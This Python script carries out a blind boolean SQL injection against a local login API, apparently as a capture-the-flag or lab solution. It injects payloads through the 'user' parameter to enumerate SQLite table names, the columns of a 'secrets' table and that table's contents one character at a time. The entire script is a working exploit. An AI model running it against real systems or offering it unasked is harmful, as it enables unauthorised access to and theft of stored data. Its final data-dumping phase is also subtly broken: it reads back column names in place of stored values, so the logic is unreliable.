import urllib.request
import urllib.parse
import string

def test_user(payload):
    url = "http://127.0.0.1:26787/api/login?user=" + urllib.parse.quote(payload) + "&name=test"
    try:
        with urllib.request.urlopen(url, timeout=5) as r:
            data = r.read().decode()
            return data
    except:
        return None

def is_true(payload):
    r = test_user(payload)
    if r is None:
        return False
    return "' AND" not in r and "' OR" not in r

# Handle special LIKE characters
def escape_like(s):
    return s.replace("'", "''").replace("\\", "\\\\").replace("%", "\\%").replace("_", "\\_")

# Now extract full table names with underscore handling
print("=== Complete table names ===")
for tbl_idx in range(0, 3):
    # Get name length again
    found_len = None
    for length in range(1, 50):
        payload = f"admin' AND (SELECT length(name) FROM sqlite_master WHERE type='table' ORDER BY name LIMIT 1 OFFSET {tbl_idx})={length}--"
        if is_true(payload):
            found_len = length
            break
    
    # Extract using hex comparison instead of LIKE (avoids underscore issue)
    tbl_name = ""
    for pos in range(1, found_len + 1):
        for c in string.ascii_lowercase + string.ascii_uppercase + string.digits + "_":
            c_hex = hex(ord(c))[2:]
            payload = f"admin' AND unicode(substr((SELECT name FROM sqlite_master WHERE type='table' ORDER BY name LIMIT 1 OFFSET {tbl_idx}),{pos},1))={ord(c)}--"
            if is_true(payload):
                tbl_name += c
                break
        else:
            tbl_name += "?"
    print(f"  Table {tbl_idx}: '{tbl_name}' (len={found_len})")

# Get columns from secrets table
print("\n=== Columns of 'secrets' table ===")
# Count columns
col_count = None
for count in range(1, 20):
    payload = f"admin' AND (SELECT count(*) FROM pragma_table_info('secrets'))={count}--"
    if is_true(payload):
        col_count = count
        print(f"  Column count: {count}")
        break

# Extract each column name
for col_idx in range(col_count):
    # Get column name length
    col_len = None
    for length in range(1, 50):
        payload = f"admin' AND (SELECT length(name) FROM pragma_table_info('secrets') ORDER BY cid LIMIT 1 OFFSET {col_idx})={length}--"
        if is_true(payload):
            col_len = length
            break
    
    # Get column name
    col_name = ""
    for pos in range(1, col_len + 1):
        for c in string.ascii_lowercase + string.ascii_uppercase + string.digits + "_":
            payload = f"admin' AND unicode(substr((SELECT name FROM pragma_table_info('secrets') ORDER BY cid LIMIT 1 OFFSET {col_idx}),{pos},1))={ord(c)}--"
            if is_true(payload):
                col_name += c
                break
        else:
            col_name += "?"
    print(f"  Column {col_idx}: '{col_name}' (len={col_len})")

# Now extract data from secrets
print("\n=== Data from 'secrets' table ===")
# Count rows
row_count = 0
for count in range(1, 100):
    payload = f"admin' AND (SELECT count(*) FROM secrets)={count}--"
    if is_true(payload):
        row_count = count
        print(f"  Row count: {count}")
        break

if col_count and row_count:
    for row_idx in range(row_count):
        for col_idx in range(col_count):
            # Get value length
            val_len = None
            for length in range(1, 200):
                col_name_q = f"(SELECT name FROM pragma_table_info('secrets') ORDER BY cid LIMIT 1 OFFSET {col_idx})"
                payload = f"admin' AND (SELECT length({col_name_q}) FROM secrets LIMIT 1 OFFSET {row_idx})={length}--"
                if is_true(payload):
                    val_len = length
                    break
            
            # Get value
            val = ""
            for pos in range(1, val_len + 1):
                for c in string.printable:
                    if c in "'\"\\\n\r\t\x0b\x0c":
                        continue
                    col_name_q = f"(SELECT name FROM pragma_table_info('secrets') ORDER BY cid LIMIT 1 OFFSET {col_idx})"
                    payload = f"admin' AND unicode(substr((SELECT {col_name_q} FROM secrets LIMIT 1 OFFSET {row_idx}),{pos},1))={ord(c)}--"
                    if is_true(payload):
                        val += c
                        break
                else:
                    val += "?"
            print(f"  [{row_idx},{col_idx}] = '{val}'")

print("\nDone phase 2")

